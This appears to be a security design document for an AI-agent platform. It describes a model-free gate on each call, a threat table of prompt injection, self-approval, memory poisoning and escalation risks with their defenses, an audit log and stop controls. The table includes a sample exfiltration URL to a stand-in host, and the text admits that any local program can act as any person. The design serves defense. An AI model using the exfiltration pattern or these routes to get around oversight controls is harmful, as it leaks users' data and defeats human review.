# Security

**Assume that the model can be talked into anything.** Everything below must hold when a page on the web has full control over what the model answers.

## The gate

Each call that a model asks for goes through one function. It is ordinary code, it uses no model, and the tests give it a model that always asks for the worst.

![The questions of the gate, in order](images/gate.svg)

At the stage `observe`, everything but reading is refused and nobody is asked.

`right_ask` gives the answer of the gate without making the call. So a person, a screen and a test see exactly what the program would do.

For a **flow**, the gate works beforehand. `duty_arm` compares each method in the flow with the rights, and `run_flow` gets the list as `allow_methods`, so hero_reflex refuses everything else. The conditions on arguments cannot be checked there. Therefore a duty only uses flows that are carried by a service or were accepted by the manager, and never one that a model wrote in the same task.

## What can go wrong, and what stops it

| Danger | What stops it |
|---|---|
| A page or mail gives orders | after reading it, each effect above `write_own` asks a person. In flows, the task that reads has no rights at all |
| Private data leaves through an address: `https://bad.site/?q=secret` | reading a page counts as sending out, when the task has private data and the address was not in the search results or the assignment |
| An employee gives itself more | the methods for staff, stages, approvals, duties and flows can never be a right |
| It says yes to its own question | `proposal_decide` takes a session of a person, and only the one who is asked |
| The thing changes after the yes | the hash of the arguments or the document is compared just before the call |
| Yes to everything, without looking | few questions, about whole things, and never two in one. We count how fast they are answered; always under three seconds means that the question is useless |
| A wrong memory stays for ever | notes from outside wait for a person, and each has its source |
| Another employee is used as a detour | a second task has its own rights, and the trust of the first |
| It spends without end | the check before each call; three failures pause the duty |
| Somebody takes over the Hero | not solved here. blood_agent is a program of this Hero, see below |

## Who acts, and for whom

**Today every program on a Hero can open a session as any person,** with `LocalSession.user_key`, and nobody asks for proof. A program without that field is this Hero itself, with all rights. That is how hero_router works now, and it means:

1. blood_agent never makes a call for an employee with its own session. It always names the person for whom the work is.
2. The called service then sees that person, and not that a virtual employee did it. **Only our log knows both.**
3. So the rights of an employee are guarded by blood_agent alone. A mistake there is not caught by the next service.

What we would like: a session that says both, *person* and *actor*, as the standard for delegation describes. Then blood_office can write "by Mira, for you" in the history of a document, and refuse an actor where only people are allowed. That is a change in hero_router and in rpcbin, and one of the open questions. The field `service_key` of an employee is kept free for it.

## Secrets

- An employee never gets a secret, and no method that gives one can be a right.
- When a service needs a key, the service reads it itself from hero_router.
- Nothing secret goes into the inputs of a flow: hero_reflex hides such values in what it shows, but its stored copy has them.
- Before a step is kept, everything that looks like a key is replaced.

## The log

`audit` keeps one line before each call with an effect and one after it: who, for whom, which version, which right or whose yes, the hash of the arguments, and the outcome. Each line holds the hash of the line before, so a line that is changed or missing shows (`audit_check`).

- **No method can write it.** `Entry` and `Step` are not stored types in the schema, on purpose: for a stored type the generator makes `_set` and `_delete`, and those would be a door.
- When the line cannot be written, the call is not made.
- A person sees what was done for them. An administrator sees all lines, but not the content of the tasks of others.

**The other stored types have these generated methods too.** `proposal_set` could turn a no into a yes. So the server refuses `_set` and `_delete` for all types, except where this table says otherwise. blood_business does this for its invoices already.

| Open for | Types |
|---|---|
| the manager | `Duty` (switched off while it changes), `Rule` |
| an administrator | `Check`, `Case` |
| nobody | all others |

## Stop

Three ways, from small to large: `task_stop`, `employee_pause`, `employee_pause_all`. They work without a model, take away the clock in hero_reflex, and cancel runs that are going on. **A message that left cannot be taken back**, and the answer says so.
